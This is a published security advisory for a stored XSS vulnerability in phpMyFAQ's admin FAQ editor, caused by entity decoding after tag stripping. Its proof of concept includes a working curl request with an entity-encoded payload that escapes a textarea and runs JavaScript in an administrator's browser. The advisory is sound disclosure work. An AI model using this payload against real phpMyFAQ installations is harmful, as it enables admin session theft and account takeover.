---
id: "ghsa-pgwp-vc7q-cvj3"
title: "GHSA-pgwp-vc7q-cvj3: phpMyFAQ has Stored XSS in Admin FAQ Editor via HTML Entity Bypass in Frontend FAQ Submission"
aliases:
  - "GHSA-pgwp-vc7q-cvj3"
  - "CVE-2026-56736"
order: 79739075
ghsa:
  id: "GHSA-pgwp-vc7q-cvj3"
  severity: "HIGH"
  published: "2026-09-24T19:28:43Z"
  modified: "2026-09-24T19:28:44Z"
  ecosystems:
    - "Packagist"
  packages:
    - "thorsten/phpmyfaq"
    - "phpmyfaq/phpmyfaq"
  cwes:
    - "CWE-79"
---

# GHSA-pgwp-vc7q-cvj3: phpMyFAQ has Stored XSS in Admin FAQ Editor via HTML Entity Bypass in Frontend FAQ Submission

| Field | Value |
| --- | --- |
| Advisory | GHSA-pgwp-vc7q-cvj3 |
| Aliases | CVE-2026-56736 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N` |
| Weaknesses | [CWE-79](https://cwe.mitre.org/data/definitions/79.html) |
| Published | 2026-09-24T19:28:43Z |
| Modified | 2026-09-24T19:28:44Z |
| Reviewed by GitHub | 2026-09-24T19:28:43Z |
| Published by NVD | 2026-09-24T15:17:24Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Packagist | thorsten/phpmyfaq | introduced 0, fixed 4.2.0-alpha |  |
| Packagist | phpmyfaq/phpmyfaq | introduced 0, fixed 4.2.0-alpha |  |

## Details

##### Summary
A stored cross-site scripting (XSS) vulnerability in phpMyFAQ allows any unauthenticated user (or low-privileged registered user) to inject arbitrary JavaScript that executes in an administrator's browser when they review or edit a user-submitted FAQ entry. This leads to admin account takeover via session theft. The vulnerability exists because `html_entity_decode()` converts HTML entities into executable HTML after `strip_tags()` has already passed them through, and the admin template renders the content with Twig's `|raw` filter without any output sanitization.

##### Details
**Vulnerable file:** `phpmyfaq/src/phpMyFAQ/Controller/Frontend/Api/FaqController.php` (lines 109-115)

```php
$answer = Filter::filterVar($data->answer, FILTER_SANITIZE_SPECIAL_CHARS);
if ($this->configuration->get(item: 'main.enableWysiwygEditorFrontend')) {
    $answer = trim(html_entity_decode((string) $answer));
}
```

**Root cause:**

`Filter::filterVar()` with `FILTER_SANITIZE_SPECIAL_CHARS` internally calls `filterSanitizeString()` which applies `strip_tags()` to remove HTML tags. However, `strip_tags()` only removes **actual HTML tag syntax** (e.g., `<script>`) — it does NOT remove **HTML entities** (e.g., `&lt;script&gt;`).

When `enableWysiwygEditorFrontend` is `true`, `html_entity_decode()` is subsequently called, which converts the surviving HTML entities into real, executable HTML. No server-side HTML sanitizer (such as the Symfony HtmlSanitizer already used elsewhere in the codebase) is applied before storing the content in the database.

**Vulnerable sink (admin template):** `phpmyfaq/assets/templates/admin/content/faq.editor.twig` (line 127)

```twig
<textarea id="editor" name="answer" class="form-control" rows="7"
          placeholder="{{ 'msgAnswer' | translate }}"
>{{ faqData['content'] | raw }}</textarea>
```

The admin FAQ editor controller (`Administration/FaqController.php`) loads the FAQ content directly from the database and passes it to the template without sanitization:

```php
$this->faq->getFaq($faqId, null, true);
$faqData = $this->faq->faqRecord; // Raw content from DB
```

**Note:** The public-facing FAQ view IS properly sanitized via `FaqHelper::cleanUpContent()` which uses Symfony HtmlSanitizer. Only the admin edit view is vulnerable.


##### PoC
**Prerequisites:**
- `main.enableWysiwygEditorFrontend` = `true` (non-default, but commonly enabled for rich-text user FAQ contributions)
- `records.allowNewFaqsForGuests` = `true` (DEFAULT value — guests can submit FAQs)
- At least one FAQ category must exist

**Step 1: Inject XSS payload as unauthenticated guest**

```bash
curl -X POST https://TARGET/api/faq/create \
  -H 'Content-Type: application/json' \
  -d '{
    "name": "Legitimate User",
    "email": "user@example.com",
    "question": "How to configure SMTP settings?",
    "answer": "&lt;/textarea&gt;&lt;img src=x onerror=alert(document.domain)&gt;&lt;textarea&gt;",
    "lang": "en",
    "keywords": "smtp email",
    "rubrik": ["1"],
    "captcha": "<valid-captcha-or-empty-if-disabled>"
  }'
```

Response: `{"success":"Thank you for your suggestion!"}`

**Processing trace:**
1. Input answer: `&lt;/textarea&gt;&lt;img src=x onerror=alert(document.domain)&gt;&lt;textarea&gt;`
2. `filterSanitizeString()` → `strip_tags()` finds no actual `<tag>` syntax → string passes through unchanged
3. `html_entity_decode()` converts entities → `</textarea><img src=x onerror=alert(document.domain)><textarea>`
4. Stored in database as raw executable HTML

**Step 2: Admin triggers XSS by reviewing the submitted FAQ**

When an administrator navigates to edit the submitted FAQ entry:
```
GET /admin/faq/edit/{faqId}/{lang}
```

The admin template renders:
```html
<textarea id="editor" name="answer" class="form-control" rows="7"
          placeholder="Answer"
></textarea><img src=x onerror=alert(document.domain)><textarea></textarea>
```

The `</textarea>` breaks out of the editor textarea element, and the `<img onerror=...>` executes JavaScript immediately in the admin's browser context.

admin stored xss alert poc
admin stored xss poc


**Note:** For logged-in users submitting FAQs, the captcha check is automatically bypassed (`BuiltinCaptcha::checkCaptchaCode()` returns `true` when user is logged in).


##### Impact
- **Stored XSS targeting administrators** — every FAQ submission is reviewed by an admin, guaranteeing payload delivery
- **Admin account takeover** — attacker can steal session cookies, create new admin accounts, or modify system configuration
- **No special privileges required** — default configuration allows guest FAQ submissions (`records.allowNewFaqsForGuests` = `true`)
- **Public view is unaffected** — the public FAQ display uses Symfony HtmlSanitizer which strips event handlers; only the admin panel is vulnerable

## References

- WEB: <https://github.com/thorsten/phpMyFAQ/security/advisories/GHSA-pgwp-vc7q-cvj3>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-56736>
- WEB: <https://github.com/thorsten/phpMyFAQ/commit/24b68068747ad632398e3b3bab2989e76e43ef82>
- PACKAGE: <https://github.com/thorsten/phpMyFAQ>
- WEB: <https://github.com/thorsten/phpMyFAQ/releases/tag/4.2.0-alpha>
